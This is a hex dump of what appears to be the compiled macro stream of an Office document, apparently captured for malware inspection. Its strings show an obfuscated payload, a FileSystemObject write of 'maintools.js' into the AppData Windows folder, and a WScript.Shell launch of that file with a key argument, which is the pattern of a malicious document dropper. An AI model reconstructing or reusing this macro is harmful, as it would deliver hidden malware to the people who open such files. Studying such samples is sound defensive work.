00000260: 09 00 09 00 02 00 8C 02  00 03 00 00 29 83 34 02  ............).4.
00000270: FF FF FF FF 08 00 00 00  FF FF FF FF C0 00 00 00  ................
00000280: 00 00 00 00 C8 00 00 00  80 01 00 00 00 00 80 00  ................
00000290: 01 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
000002A0: 00 00 00 00 00 00 00 00  00 00 00 00 1B 09 A0 00  ................
000002B0: 00 00 11 00 69 83 36 02  FF FF FF FF 10 00 00 00  ....i.6.........
000002C0: FF FF FF FF 03 01 FF FF  00 00 00 00 FF FF FF FF  ................
000002D0: 80 01 00 00 60 84 38 02  FF FF FF FF FC FF FF FF  ....`.8.........
000002E0: FF FF FF FF 11 00 FF FF  00 00 00 00 0B 12 3C 02  ..............<.
000002F0: 50 01 00 00 01 00 00 60  00 00 00 00 FF FF FF FF  P......`........
00000300: FF FF FF FF 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000310: 00 00 00 00 FF FF FF FF  00 00 00 00 0E 00 00 00  ................
00000320: 00 00 00 00 FF FF FF FF  FF FF FF FF FF FF 01 00  ................
00000330: 08 00 08 00 0B 00 84 00  00 03 00 00 0B 12 46 02  ..............F.
00000340: FF FF FF FF 02 00 00 60  00 00 00 00 FF FF FF FF  .......`........
00000350: FF FF FF FF 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000360: 00 00 00 00 F8 03 00 00  68 FE FF FF 6B 00 00 00  ........h...k...
00000370: 00 00 00 00 FF FF FF FF  FF FF FF FF FF FF 02 00  ................
00000380: 3F 00 3F 00 13 00 84 00  00 03 00 00 40 84 4A 02  ?.?.........@.J.
00000390: FF FF FF FF E8 FF FF FF  FF FF FF FF 0C 00 FF FF  ................
000003A0: 00 00 00 00 60 84 4C 02  FF FF FF FF E4 FF FF FF  ....`.L.........
000003B0: FF FF FF FF 03 00 FF FF  00 00 00 00 60 84 36 02  ............`.6.
000003C0: FF FF FF FF E0 FF FF FF  FF FF FF FF 03 00 FF FF  ................
000003D0: 00 00 00 00 20 84 54 02  FF FF FF FF 80 FF FF FF  .... .T.........
000003E0: FF FF FF FF 20 02 00 00  00 00 00 00 00 00 80 00  .... ...........
000003F0: 01 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000400: 00 00 00 00 00 00 00 00  00 00 00 00 1B 08 00 02  ................
00000410: 00 00 11 00 01 00 00 00  18 00 00 00 00 00 00 00  ................
00000420: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000430: 00 00 00 00 1B 08 28 02  00 00 0C 00 60 84 56 02  ......(.....`.V.
00000440: FF FF FF FF 78 FF FF FF  FF FF FF FF 08 00 FF FF  ....x...........
00000450: 00 00 00 00 40 84 5C 02  D0 01 00 00 60 FF FF FF  ....@.\.....`...
00000460: FF FF FF FF 0C 00 FF FF  00 00 00 00 40 84 5E 02  ............@.^.
00000470: E8 01 00 00 48 FF FF FF  FF FF FF FF 0C 00 FF FF  ....H...........
00000480: 00 00 00 00 40 84 60 02  FF FF FF FF 30 FF FF FF  ....@.`.....0...
00000490: FF FF FF FF 0C 00 FF FF  00 00 00 00 40 84 66 02  ............@.f.
000004A0: A0 01 00 00 18 FF FF FF  FF FF FF FF 0C 00 FF FF  ................
000004B0: 00 00 00 00 20 84 6C 02  80 02 00 00 D8 FE FF FF  .... .l.........
000004C0: FF FF FF FF 00 03 00 00  00 00 00 00 00 00 80 00  ................
000004D0: 01 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
000004E0: 00 00 00 00 00 00 00 00  00 00 00 00 1B 08 E0 02  ................
000004F0: 00 00 11 00 60 84 6E 02  B8 01 00 00 D4 FE FF FF  ....`.n.........
00000500: FF FF FF FF 03 00 FF FF  00 00 00 00 01 00 00 00  ................
00000510: 18 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000520: 00 00 00 00 00 00 00 00  00 00 00 00 1B 08 20 03  .............. .
00000530: 00 00 0C 00 40 84 74 02  FF FF FF FF 88 FE FF FF  ....@.t.........
00000540: FF FF FF FF 0C 00 FF FF  00 00 00 00 FF FF FF FF  ................
00000550: 98 00 00 00 EA 80 2E 02  98 03 00 00 00 00 00 00  ................
00000560: FF FF FF FF 08 00 FF FF  00 00 00 00 00 00 00 40  ...............@
00000570: 00 00 00 00 FF FF FF FF  FF FF FF FF 00 00 00 00  ................
00000580: 00 00 00 00 EA 80 30 02  FF FF FF FF 08 00 00 00  ......0.........
00000590: FF FF FF FF 08 00 FF FF  00 00 01 00 01 00 00 40  ...............@
000005A0: 00 00 00 00 FF FF FF FF  FF FF FF FF 00 00 00 00  ................
000005B0: 00 00 00 00 02 83 2C 02  FF FF FF FF 00 00 00 00  ......,.........
000005C0: FF FF FF FF 20 00 00 00  00 00 FF FF FF FF FF FF  .... ...........
000005D0: 00 00 00 00 FF FF FF FF  FF FF FF FF 00 00 00 00  ................
000005E0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
000005F0: 98 02 00 00 38 06 00 00  FF FF FF FF B0 02 00 00  ....8...........
00000600: 50 06 00 00 FF FF FF FF  FF FF FF FF C8 02 00 00  P...............
00000610: FF FF FF FF FF FF FF FF  FF FF FF FF 50 02 00 00  ............P...
00000620: 08 03 00 00 FF FF FF FF  C8 04 00 00 B0 04 00 00  ................
00000630: F8 04 00 00 FF FF FF FF  E0 04 00 00 FF FF FF FF  ................
00000640: F0 05 00 00 FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000650: FF FF FF FF 40 05 00 00  FF FF FF FF B8 05 00 00  ....@...........
00000660: FF FF FF FF FF FF FF FF  FF FF FF FF 68 05 00 00  ............h...
00000670: FF FF FF FF FF FF FF FF  FF FF FF FF 20 06 00 00  ............ ...
00000680: 58 05 00 00 FF FF FF FF  50 02 4E 02 B0 00 5A 02  X.......P.N...Z.
00000690: 58 02 42 02 32 02 70 02  08 00 00 00 40 04 FE FF  X.B.2.p.....@...
000006A0: FF FF FF FF D8 FF FF FF  FF FF FF FF 09 00 FF FF  ................
000006B0: 20 00 00 00 40 04 FE FF  68 06 00 00 D0 FF FF FF   ...@...h.......
000006C0: FF FF FF FF 08 00 FF FF  20 00 00 00 40 04 FE FF  ........ ...@...
000006D0: 10 05 00 00 B8 FF FF FF  FF FF FF FF 0C 00 FF FF  ................
000006E0: 20 00 00 00 40 04 FE FF  28 05 00 00 A0 FF FF FF   ...@...(.......
000006F0: FF FF FF FF 0C 00 FF FF  20 00 00 00 40 04 FE FF  ........ ...@...
00000700: FF FF FF FF 88 FF FF FF  FF FF FF FF 0C 00 FF FF  ................
00000710: 20 00 00 00 40 04 FE FF  08 06 00 00 00 FF FF FF   ...@...........
00000720: FF FF FF FF 0C 00 FF FF  20 00 00 00 40 04 FE FF  ........ ...@...
00000730: FF FF FF FF F8 FE FF FF  FF FF FF FF 09 00 FF FF  ................
00000740: 20 00 00 00 80 05 00 00  40 05 00 00 16 00 00 00   .......@.......
00000750: 00 00 00 00 40 04 FE FF  90 05 00 00 F0 FE FF FF  ....@...........
00000760: FF FF FF FF 14 00 FF FF  20 00 00 00 A8 05 00 00  ........ .......
00000770: 68 05 00 00 16 00 00 00  00 00 00 00 40 04 FE FF  h...........@...
00000780: FF FF FF FF E8 FE FF FF  FF FF FF FF 14 00 FF FF  ................
00000790: 20 00 00 00 D0 05 00 00  90 05 00 00 16 00 00 00   ...............
000007A0: 00 00 00 00 40 04 FE FF  FF FF FF FF E0 FE FF FF  ....@...........
000007B0: FF 6F FF FF 14 00 FF FF  20 00 00 00 E0 05 00 00  .o...... .......
000007C0: B8 05 00 00 16 00 00 00  00 00 00 00 FF FF FF FF  ................
000007D0: B8 05 00 00 19 00 00 00  00 00 00 00 40 04 FE FF  ............@...
000007E0: FF FF FF FF D0 FE FF FF  FF FF FF FF 03 00 FF FF  ................
000007F0: 20 00 00 00 40 04 FE FF  FF FF FF FF B8 FE FF FF   ...@...........
00000800: FF FF FF FF 0C 00 FF FF  20 00 00 00 98 04 00 00  ........ .......
00000810: 30 02 2E 02 00 00 00 00  00 00 00 00 00 00 00 00  0...............
00000820: 02 00 00 00 40 04 40 02  68 02 00 00 A0 FE FF FF  ....@.@.h.......
00000830: FF FF FF FF 0C 00 FF FF  00 00 00 00 40 04 76 02  ............@.v.
00000840: 48 03 00 00 70 FE FF FF  FF FF FF FF 0C 00 FF FF  H...p...........
00000850: 00 00 00 00 40 04 FE FF  FF FF FF FF 68 FE FF FF  ....@.......h...
00000860: FF FF FF FF 08 00 FF FF  20 00 00 00 58 07 00 00  ........ ...X...
00000870: 20 07 00 00 FF FF FF FF  FF FF FF FF C8 00 00 00   ...............
00000880: E8 00 00 00 FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000890: 80 00 00 00 FF FF FF FF  FF FF FF FF FF FF FF FF  ................
000008A0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
000008B0: FF FF FF FF FF FF FF FF  08 08 00 00 FF FF FF FF  ................
000008C0: 70 07 00 00 FF FF FF FF  FF FF FF FF FF FF FF FF  p...............
000008D0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
000008E0: B8 07 00 00 FF FF FF FF  FF FF FF FF FF FF FF FF  ................
000008F0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000900: 20 07 00 00 FF FF FF FF  38 07 00 00 60 04 32 02   .......8...`.2.
00000910: FF FF FF FF FE FF FF FF  FF FF FF FF 0B 00 FF FF  ................
00000920: 08 00 00 00 48 07 00 00  20 07 00 00 00 00 E3 3B  ....H... ......;
00000930: 07 E0 7D 77 D0 07 00 00  FF FF FF FF 00 00 9D 73  ..}w...........s
00000940: 5E BF DE BF 40 04 3A 02  FF FF FF FF E0 FF FF FF  ^...@.:.........
00000950: FF FF FF FF 0C 00 FF FF  00 00 00 00 40 04 FE FF  ............@...
00000960: 88 07 00 00 C8 FF FF FF  FF FF FF FF 0C 00 FF FF  ................
00000970: 20 00 00 00 40 04 FE FF  A0 07 00 00 B0 FF FF FF   ...@...........
00000980: FF FF FF FF 0C 00 FF FF  20 00 00 00 40 04 FE FF  ........ ...@...
00000990: FF FF FF FF 98 FF FF FF  FF FF FF FF 0C 00 FF FF  ................
000009A0: 20 00 00 00 40 04 FE FF  E0 07 00 00 80 FF FF FF   ...@...........
000009B0: FF FF FF FF 0C 00 FF FF  20 00 00 00 F8 07 00 00  ........ .......
000009C0: B8 07 00 00 03 00 74 13  C1 B7 AD 1F 40 04 FE FF  ......t.....@...
000009D0: FF FF FF FF 68 FF FF FF  FF 1F FF FF 0C 00 FF FF  ....h...........
000009E0: 20 00 00 00 38 08 00 00  E0 07 00 00 03 00 9B 9C   ...8...........
000009F0: 94 FA DF 86 40 04 FE FF  20 08 00 00 50 FF FF FF  ....@... ...P...
00000A00: FF FF FF FF 0C 00 FF FF  20 00 00 00 40 04 FE FF  ........ ...@...
00000A10: FF FF FF FF 38 FF FF FF  FF FF FF FF 0C 00 FF FF  ....8...........
00000A20: 20 00 00 00 FF FF FF FF  E0 07 00 00 06 00 6E 44   .............nD
00000A30: 4B 91 7C A4 FF FF FF FF  50 05 00 00 03 00 03 00  K.|.....P.......
00000A40: 02 00 00 00 00 00 00 00  00 00 00 00 30 00 00 00  ............0...
00000A50: FF FF FF FF 68 03 00 00  FF FF FF FF FF FF FF FF  ....h...........
00000A60: FF FF FF FF 50 01 00 00  FF FF FF FF 98 03 00 00  ....P...........
00000A70: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000A80: FF FF FF FF C8 03 00 00  00 00 00 00 00 00 00 00  ................
00000A90: 18 00 00 00 08 00 FF FF  FF FF 00 00 00 00 FF FF  ................
00000AA0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00000AB0: FF FF FF FF FF FF 00 00  08 00 00 00 00 00 61 F2  ..............a.
00000AC0: 02 5A 06 00 01 24 00 2A  00 5C 00 52 00 66 00 66  .Z...$.*.\.R.f.f
00000AD0: 00 66 00 66 00 2A 00 30  00 33 00 35 00 61 00 30  .f.f.*.0.3.5.a.0
00000AE0: 00 32 00 66 00 32 00 36  00 31 00 01 12 00 2A 00  .2.f.2.6.1....*.
00000AF0: 5C 00 52 00 31 00 2A 00  23 00 31 00 37 00 62 00  \.R.1.*.#.1.7.b.
00000B00: 01 10 00 2A 00 5C 00 52  00 31 00 2A 00 23 00 63  ...*.\.R.1.*.#.c
00000B10: 00 31 00 01 10 00 2A 00  5C 00 52 00 31 00 2A 00  .1....*.\.R.1.*.
00000B20: 23 00 63 00 36 00 01 10  00 2A 00 5C 00 52 00 30  #.c.6....*.\.R.0
00000B30: 00 2A 00 23 00 31 00 32  00 01 0E 00 2A 00 5C 00  .*.#.1.2....*.\.
00000B40: 52 00 30 00 2A 00 23 00  34 00 01 0E 00 2A 00 5C  R.0.*.#.4....*.\
00000B50: 00 52 00 30 00 2A 00 23  00 66 00 01 10 00 2A 00  .R.0.*.#.f....*.
00000B60: 5C 00 52 00 30 00 2A 00  23 00 31 00 37 00 DF 02  \.R.0.*.#.1.7...
00000B70: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000B80: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000B90: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
00000BA0: 00 00 00 00 00 00 00 00  00 00 00 FE CA 01 00 52  ...............R
00000BB0: 00 00 80 08 00 08 00 00  00 00 00 00 00 00 80 08  ................
00000BC0: 00 08 00 00 00 08 00 00  00 42 85 0C 00 06 00 06  .........B......
00000BD0: 00 10 00 00 00 00 80 08  00 08 00 00 00 18 00 00  ................
00000BE0: 00 00 81 08 00 08 00 12  00 20 00 00 00 00 81 08  ......... ......
00000BF0: 00 18 00 32 00 28 00 00  00 00 81 08 00 1A 00 2E  ...2.(..........
00000C00: 00 40 00 00 00 00 81 08  00 20 00 3C 00 60 00 00  .@....... .<.`..
00000C10: 00 00 81 08 00 0A 00 16  00 80 00 00 00 00 81 08  ................
00000C20: 00 06 00 10 00 90 00 00  00 04 81 08 00 02 00 08  ................
00000C30: 00 98 00 00 00 22 81 08  00 06 00 10 00 A0 00 00  ....."..........
00000C40: 00 00 81 08 00 04 00 00  00 A8 00 00 00 00 81 08  ................
00000C50: 00 0A 00 00 00 B0 00 00  00 00 81 08 00 04 00 00  ................
00000C60: 00 C0 00 00 00 00 81 08  00 2A 00 00 00 C8 00 00  .........*......
00000C70: 00 00 81 08 00 1A 00 00  00 F8 00 00 00 00 81 08  ................
00000C80: 00 08 00 00 00 18 01 00  00 04 81 08 00 02 00 00  ................
00000C90: 00 20 01 00 00 22 81 08  00 06 00 06 00 28 01 00  . ...".......(..
00000CA0: 00 00 81 08 00 04 00 0C  00 30 01 00 00 00 80 08  .........0......
00000CB0: 00 08 00 00 00 38 01 00  00 00 80 08 00 08 00 00  .....8..........
00000CC0: 00 40 01 00 00 00 80 08  00 08 00 00 00 48 01 00  .@...........H..
00000CD0: 00 00 81 08 00 12 00 4A  00 50 01 00 00 00 81 08  .......J.P......
00000CE0: 00 08 00 24 00 68 01 00  00 00 81 08 00 16 00 4E  ...$.h.........N
00000CF0: 00 70 01 00 00 00 80 08  00 08 00 00 00 88 01 00  .p..............
00000D00: 00 00 81 08 00 10 00 22  00 90 01 00 00 00 81 08  ......."........
00000D10: 00 10 00 1E 00 A0 01 00  00 00 80 08 00 08 00 00  ................
00000D20: 00 B0 01 00 00 00 81 08  00 12 00 40 00 B8 01 00  ...........@....
00000D30: 00 00 80 08 00 0E 00 00  00 D0 01 00 00 00 80 08  ................
00000D40: 00 08 00 00 00 E0 01 00  00 00 81 08 00 20 00 28  ............. .(
00000D50: 00 E8 01 00 00 00 81 08  00 5C 00 1A 00 08 02 00  .........\......
00000D60: 00 00 81 08 00 14 00 28  00 68 02 00 00 00 80 08  .......(.h......
00000D70: 00 08 00 00 00 80 02 00  00 00 81 08 00 10 00 2C  ...............,
00000D80: 00 88 02 00 00 00 81 08  00 04 00 0C 00 98 02 00  ................
00000D90: 00 00 81 08 00 02 00 06  00 A0 02 00 00 00 81 08  ................
00000DA0: 00 0E 00 1C 00 A8 02 00  00 00 81 08 00 0C 00 1A  ................
00000DB0: 00 B8 02 00 00 00 81 08  00 02 00 10 00 C8 02 00  ................
00000DC0: 00 00 81 08 00 04 00 16  00 D0 02 00 00 00 80 08  ................
00000DD0: 00 08 00 00 00 D8 02 00  00 00 80 08 00 08 00 00  ................
00000DE0: 00 E0 02 00 00 00 81 08  00 08 00 12 00 E8 02 00  ................
00000DF0: 00 00 81 08 00 10 00 22  00 F0 02 00 00 00 81 08  ......."........
00000E00: 00 16 00 34 00 00 03 00  00 00 81 08 00 1A 00 2C  ...4...........,
00000E10: 00 18 03 00 00 00 81 08  00 04 00 0C 00 38 03 00  .............8..
00000E20: 00 00 81 08 00 02 00 06  00 40 03 00 00 00 81 08  .........@......
00000E30: 00 2E 00 56 00 48 03 00  00 00 81 08 00 2A 00 28  ...V.H.......*.(
00000E40: 00 78 03 00 00 00 81 08  00 12 00 38 00 A8 03 00  .x.........8....
00000E50: 00 00 81 08 00 16 00 44  00 C0 03 00 00 00 81 08  .......D........
00000E60: 00 02 00 06 00 D8 03 00  00 00 81 08 00 08 00 0E  ................
00000E70: 00 E0 03 00 00 00 80 08  00 08 00 00 00 E8 03 00  ................
00000E80: 00 00 81 08 00 08 00 24  00 F0 03 00 00 00 81 08  .......$........
00000E90: 00 22 00 32 00 F8 03 00  00 00 81 08 00 12 00 20  .".2........... 
00000EA0: 00 20 04 00 00 00 81 08  00 10 00 1E 00 38 04 00  . ...........8..
00000EB0: 00 00 81 08 00 0A 00 10  00 48 04 00 00 00 81 08  .........H......
00000EC0: 00 08 00 0E 00 58 04 00  00 00 81 08 00 1E 00 28  .....X.........(
00000ED0: 00 60 04 00 00 00 81 08  00 3A 00 56 00 80 04 00  .`.......:.V....
00000EE0: 00 00 81 08 00 0A 00 2C  00 C0 04 00 00 00 81 08  .......,........
00000EF0: 00 02 00 08 00 D0 04 00  00 00 80 08 00 04 00 00  ................
00000F00: 00 D8 04 00 00 00 81 08  00 0A 00 10 00 E0 04 00  ................
00000F10: 00 00 81 08 00 0A 00 2C  00 F0 04 00 00 04 81 08  .......,........
00000F20: 00 02 00 08 00 00 05 00  00 00 80 09 00 00 00 00  ................
00000F30: 00 FF FF FF FF 00 80 09  00 00 00 00 00 FF FF FF  ................
00000F40: FF 00 80 09 00 00 00 00  00 FF FF FF FF 00 80 09  ................
00000F50: 00 00 00 00 00 FF FF FF  FF 00 80 09 00 00 00 00  ................
00000F60: 00 FF FF FF FF 00 80 09  00 00 00 00 00 FF FF FF  ................
00000F70: FF 00 80 09 00 00 00 00  00 FF FF FF FF 00 80 09  ................
00000F80: 00 00 00 00 00 FF FF FF  FF FF FF FF FF 01 01 10  ................
00000F90: 05 00 00 5D 20 F5 04 68  03 00 00 5D 20 F5 04 98  ...] ..h...] ...
00000FA0: 03 00 00 96 08 30 00 00  00 00 00 5D 00 F5 04 E8  .....0.....]....
00000FB0: 00 00 00 AC 00 2D 00 27  00 38 02 02 01 20 00 3A  .....-.'.8... .:
00000FC0: 02 01 01 AC 00 00 00 20  00 36 02 AC 00 01 00 0C  ....... .6......
00000FD0: 00 92 00 20 00 3A 02 24  00 34 02 01 00 20 00 38  ... .:.$.4... .8
00000FE0: 02 02 00 20 00 3A 02 2B  00 34 02 01 00 00 00 00  ... .:.+.4......
00000FF0: 00 00 00 20 00 38 02 AC  00 63 00 02 00 1D 00 20  ... .8...c..... 
00001000: 00 3A 02 AC 00 FE 00 0D  00 1D 00 02 00 1D 00 27  .:.............'
00001010: 00 38 02 02 01 20 00 3A  02 01 01 CB 00 2D 00 65  .8... .:.....-.e
00001020: 00 62 00 BA 04 27 00 32  02 00 00 69 00 FF FF 68  .b...'.2...i...h
00001030: 04 00 00 96 04 00 01 00  00 00 00 CC 04 00 00 58  ...............X
00001040: 04 00 00 20 00 2E 02 41  40 3E 02 01 00 61 00 31  ... ...A@>...a.1
00001050: 00 2D 00 CC 04 00 00 40  04 00 00 F0 00 B9 00 1A  .-.....@........
00001060: 00 53 63 72 69 70 74 69  6E 67 2E 46 69 6C 65 53  .Scripting.FileS
00001070: 79 73 74 65 6D 4F 62 6A  65 63 74 24 00 42 02 01  ystemObject$.B..
00001080: 00 2E 00 40 02 62 00 64  00 7D 00 20 00 30 02 B9  ...@.b.d.}. .0..
00001090: 00 04 00 5C 2A 2E 2A 11  00 BA 04 20 00 40 02 42  ...\*.*.... .@.B
000010A0: 40 44 02 02 00 00 00 00  00 00 00 F0 00 B2 00 2E  @D..............
000010B0: 00 40 02 6F 00 FF FF E0  03 00 00 96 04 50 01 00  .@.o.........P..
000010C0: 00 00 00 CC 00 48 02 D0  03 00 00 5D 00 F5 04 A0  .....H.....]....
000010D0: 01 00 00 5D 00 F5 04 B8  01 00 00 5D 00 F5 04 D0  ...].......]....
000010E0: 01 00 00 20 00 50 02 21  00 52 02 24 00 4E 02 01  ... .P.!.R.$.N..
000010F0: 00 27 00 4C 02 00 00 00  00 00 00 20 00 B0 00 27  .'.L....... ...'
00001100: 00 4A 02 20 00 50 02 21  00 52 02 1D 00 20 00 4A  .J. .P.!.R... .J
00001110: 02 1E 00 AB 00 CF 00 20  00 00 00 5D 00 F5 04 E8  ....... ...]....
00001120: 01 00 00 D1 00 20 00 4C  02 E4 00 54 02 01 00 48  ..... .L...T...H
00001130: 02 00 00 20 00 4A 02 1E  00 AC 00 01 00 20 00 54  ... .J....... .T
00001140: 02 98 00 5D 00 F5 04 50  02 00 00 20 00 54 02 20  ...]...P... .T. 
00001150: 00 5A 02 24 00 58 02 02  00 27 00 56 02 00 00 00  .Z.$.X...'.V....
00001160: 00 00 00 5D 00 F5 04 68  02 00 00 F5 04 80 02 00  ...]...h........
00001170: 00 00 00 5D 00 F5 04 98  02 00 00 F0 00 B9 00 0F  ...]............
00001180: 00 76 62 73 63 72 69 70  74 2E 72 65 67 65 78 70  .vbscript.regexp
00001190: 00 24 00 42 02 01 00 2E  00 60 02 B9 00 50 00 4D  .$.B.....`...P.M
000011A0: 78 4F 48 38 70 63 72 6C  65 70 44 33 53 52 66 46  xOH8pcrlepD3SRfF
000011B0: 35 66 66 56 54 79 38 36  58 65 34 31 4C 32 71 4C  5ffVTy86Xe41L2qL
000011C0: 6E 71 54 64 35 64 35 52  37 49 71 38 37 6D 57 47  nqTd5d5R7Iq87mWG
000011D0: 45 53 35 35 66 73 77 67  47 38 34 68 49 52 64 58  ES55fswgG84hIRdX
000011E0: 37 34 64 6C 62 31 53 69  46 4F 6B 52 31 48 68 20  74dlb1SiFOkR1Hh 
000011F0: 00 60 02 28 00 62 02 60  00 60 00 F0 00 20 00 56  .`.(.b.`.`... .V
00001200: 02 20 00 60 02 25 00 64  02 01 00 2E 00 5E 02 80  . .`.%.d.....^..
00001210: 00 80 00 5D 00 F5 04 B0  02 00 00 20 00 5E 02 21  ...]....... .^.!
00001220: 00 68 02 AC 00 00 00 05  00 9C 00 9A 00 48 02 68  .h...........H.h
00001230: 02 00 00 6B 00 FF FF 60  02 00 00 02 01 20 00 5C  ...k...`..... .\
00001240: 02 01 01 20 00 5E 02 93  00 70 00 20 00 5C 02 21  ... .^...p. .\.!
00001250: 00 6A 02 27 00 66 02 40  00 70 00 79 00 FF FF 38  .j.'.f.@.p.y...8
00001260: 02 00 00 02 01 CA 00 30  02 00 00 5D 00 F5 04 C8  .......0...]....
00001270: 02 00 00 5D 00 F5 04 08  03 00 00 AC 00 BB 41 27  ...]..........A'
00001280: 00 6E 02 D1 00 20 00 6E  02 E4 00 6C 02 01 00 40  .n... .n...l...@
00001290: 03 00 00 20 00 4A 02 1E  00 20 00 66 02 AC 00 51  ... .J... .f...Q
000012A0: 00 0B 00 20 00 6C 02 98  00 F0 00 24 00 6C 02 00  ... .l.....$.l..
000012B0: 00 20 00 6E 02 AC 00 01  00 0B 00 24 00 32 02 02  . .n.......$.2..
000012C0: 00 15 00 9C 00 C0 00 40  00 90 00 9A 00 48 02 C8  .......@.....H..
000012D0: 01 00 00 6B 00 FF FF C0  01 00 00 B9 00 07 00 61  ...k...........a
000012E0: 70 70 64 61 74 61 00 24  00 70 02 01 00 B9 00 12  ppdata.$.p......
000012F0: 00 5C 4D 69 63 72 6F 73  6F 66 74 5C 57 69 6E 64  .\Microsoft\Wind
00001300: 6F 77 73 11 00 27 00 30  02 50 00 F0 00 B9 00 1A  ows..'.0.P......
00001310: 00 53 63 72 69 70 74 69  6E 67 2E 46 69 6C 65 53  .Scripting.FileS
00001320: 79 73 74 65 6D 4F 62 6A  65 63 74 24 00 42 02 01  ystemObject$.B..
00001330: 00 2E 00 40 02 30 00 90  00 90 00 20 00 30 02 20  ...@.0..... .0. 
00001340: 00 40 02 25 00 72 02 01  00 15 00 9C 00 80 00 80  .@.%.r..........
00001350: 00 70 00 B9 00 07 00 61  70 70 64 61 74 61 00 24  .p.....appdata.$
00001360: 00 70 02 01 00 27 00 30  02 60 00 6B 00 FF FF 28  .p...'.0.`.k...(
00001370: 01 00 00 F0 00 B2 00 2E  00 40 02 5D 00 F5 04 48  .........@.]...H
00001380: 03 00 00 20 00 B0 00 27  00 74 02 20 00 30 02 B9  ... ...'.t. .0..
00001390: 00 01 00 5C 00 11 00 B9  00 0C 00 6D 61 69 6E 74  ...\.......maint
000013A0: 6F 6F 6C 73 2E 6A 73 11  00 27 00 2E 02 FF FF FF  ools.js..'......
000013B0: FF FF FF 20 00 2E 02 1D  00 20 00 74 02 1E 00 AB  ... ..... .t....
000013C0: 00 CF 00 20 00 FF FF FF  FF FF FF 20 00 74 02 1E  ... ....... .t..
000013D0: 00 AC 00 01 00 20 00 6C  02 E2 00 20 00 74 02 1E  ..... .l... .t..
000013E0: 00 56 00 01 00 FF FF FF  FF FF FF 20 00 6C 02 72  .V......... .l.r
000013F0: 00 01 00 F0 00 B9 00 0D  00 57 53 63 72 69 70 74  .........WScript
00001400: 2E 53 68 65 6C 6C 00 24  00 42 02 01 00 2E 00 76  .Shell.$.B.....v
00001410: 02 FF FF B9 00 01 00 22  00 20 00 2E 02 0B 00 B9  .......". ......
00001420: 00 01 00 22 00 0B 00 B9  00 15 00 20 45 7A 5A 45  ..."....... EzZE
00001430: 54 63 53 58 79 4B 41 64  46 5F 65 35 49 32 69 31  TcSXyKAdF_e5I2i1
00001440: 00 0B 00 20 00 76 02 42  40 78 02 01 00 FF FF 20  ... .v.B@x..... 
00001450: 00 00 00 20 00 50 02 42  40 7A 02 00 00 FF FF FF  ... .P.B@z......
00001460: FF FF FF 7C 00 FF FF 30  00 00 00 A3 00 48 02 28  ...|...0.....H.(
00001470: 00 00 00 20 00 74 02 1E  00 56 00 01 00 FF FF 00  ... .t...V......
00001480: 00 00 00 20 00 50 02 42  40 7A 02 00 00 FF FF FF  ... .P.B@z......
00001490: FF FF FF 6F 00 FF FF 00  00 00 00 FF FF FF FF F0  ...o............
000014A0: 02 00 00 FF FF FF FF 01  01 F0 00 00 00 FF FF FF  ................
000014B0: FF 78 00 00 00 00 00 00  60 00 01 00 00 FF FF FF  .x......`.......
000014C0: FF 02 09 08 08 00 00 00  00 00 00 00 00 01 00 00  ................
000014D0: 60 00 01 00 00 08 00 00  00 00 14 00 00 02 00 00  `...............
000014E0: 60 00 01 00 00 20 00 00  00 00 14 00 00 00 00 00  `.... ..........
000014F0: 00 03 01 00 00 30 00 00  00 02 02 08 08 09 00 24  .....0.........$
00001500: 00 00 00 00 00 01 00 00  00 03 01 00 00 40 00 00  .............@..
00001510: 00 02 02 08 08 00 00 00  00 00 00 00 00 02 00 00  ................
00001520: 00 02 01 00 00 58 00 00  00 01 02 07 00 03 00 00  .....X..........
00001530: 00 02 01 00 00 70 00 00  00 01 01 08 00 04 00 00  .....p..........
00001540: 00 02 01 00 00 FF FF FF  FF 04 14 08 08 02 02 00  ................
00001550: 00 00 00 00 00 05 00 00  00 02 01 00 00 90 00 00  ................
00001560: 00 03 14 08 07 07 00 00  00 00 00 00 00 06 00 00  ................
00001570: 00 02 01 00 00 A8 00 00  00 02 14 08 08 20 C4 5A  ............. .Z
00001580: 07 00 00 00 00 07 00 00  00 03 01 00 00 C0 00 00  ................
00001590: 00 01 02 08 00 FF FF FF  FF 10 00 00 00 80 00 00  ................
000015A0: 00 D8 00 00 00 FF FF FF  FF FF FF FF FF FF FF FF  ................
000015B0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
000015C0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
000015D0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
000015E0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
000015F0: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00001600: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00001610: FF FF FF FF FF FF FF FF  FF FF FF FF FF FF FF FF  ................
00001620: FF 00 00 01 A6 B5 00 41  74 74 72 69 62 75 74 00  .......Attribut.
00001630: 65 20 56 42 5F 4E 61 6D  00 65 20 3D 20 22 4D 6F  e VB_Nam.e = "Mo
00001640: 64 00 75 6C 65 31 22 0D  0A 50 00 75 62 6C 69 63  d.ule1"..P.ublic
00001650: 20 4F 42 00 4B 48 4C 72  43 33 76 45 00 44 6A 56   OB.KHLrC3vE.DjV
00001660: 4C 20 41 73 20 12 53 00  D8 6E 67 06 80 42 38 71  L As .S..ng..B8q
00001670: 00 65 6E 32 54 34 33 33  44 10 73 31 62 57 09 42  .en2T433D.s1bW.B
